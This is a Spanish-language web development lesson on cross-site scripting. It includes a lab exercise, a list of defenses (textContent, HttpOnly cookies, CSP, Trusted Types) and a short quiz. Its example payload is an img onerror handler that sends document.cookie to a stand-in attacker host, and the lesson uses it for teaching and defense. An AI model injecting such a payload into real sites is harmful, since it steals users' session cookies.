# JavaScript
## Vulnerabilidades

### <abbr title="Cross-Site Scripting">XSS</abbr>

Ocurre cuando un usuario malicioso introduce en un campo código susceptible de ser interpretado por el navegador (HTML y/o JavaScript) de otros usuarios[^1].

El código más sencillo capaz de explotar la vulnerabilidad es:
```html
<img src='no' onerror="this.src='https://malo.web/robo?cookie=' + document.cookie;this.onerror=null;">
```

> **❓ Ejercicio:** _Introduce el código anterior en la [web vulnerable del tema de HTML](../../tema3/html/vulnerabilidades.html). Utilizando el inspector del navegador, averigua cómo se envían las cookies al atacante y piensa cómo arreglarías los problemas de dicha web._
> <details><summary><em>Diagrama solución...</em></summary><br>
> <object type="image/svg+xml" data="./files/xss.excalidraw.svg" width="100%"></object>
> </details>
> <br>

Para prevenir el XSS:
1. Usar [`textContent`](../../tema5/js/apis-dom-creacion.html#innerHTML) en lugar de `innerHTML` para mostrar el contenido introducido por los usuarios: lo trata como texto, nunca como HTML.
1. No utilizar el [`eval`](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/eval) de JavaScript.
1. Configurar las cookies de sesión para que sean [`HttpOnly`](../../tema2/http/cookies.html#httponly), de modo que no estarán presentes en el `document.cookie`.
1. Nunca guardar credenciales en el [Web Storage](../../tema5/js/apis-almacenamiento-webstorage.html).
1. Enviar desde el servidor la cabecera [`Content-Security-Policy`](https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP) (CSP), que indica al navegador de dónde puede cargar scripts. Por ejemplo, `Content-Security-Policy: script-src 'self'` solo permite los ficheros JS del propio origen y bloquea los scripts y atributos `onerror="..."` escritos dentro del HTML, como el del ejemplo anterior. Otro motivo para usar `addEventListener` en ficheros `.js`.

> 🔍 **Nota:** _Los navegadores están incorporando defensas nuevas: [Trusted Types](https://developer.mozilla.org/en-US/docs/Web/API/Trusted_Types_API), disponible en las versiones actuales de los navegadores principales desde 2026, obliga (activado con CSP) a pasar todo el HTML que se asigna a `innerHTML` por una función de saneado. [`element.setHTML(html)`](https://developer.mozilla.org/en-US/docs/Web/API/Element/setHTML) inserta HTML eliminando lo peligroso (scripts, `onerror`...), pero aún no está disponible en todos los navegadores._

> **🧠 Autoevaluación:** ¿Cuál de estas formas de mostrar un comentario escrito por un usuario es segura frente a XSS?
> - [ ] `element.innerHTML = comment`
> - [x] `element.textContent = comment`
> - [ ] `document.write(comment)`

[^1]: Cuando el código inyectado lo interpreta el servidor, por ejemplo como SQL, la vulnerabilidad es otra: [SQL Injection](../../tema8/persistencia/vulnerabilidades.html), que ya viste en el tema de Persistencia.
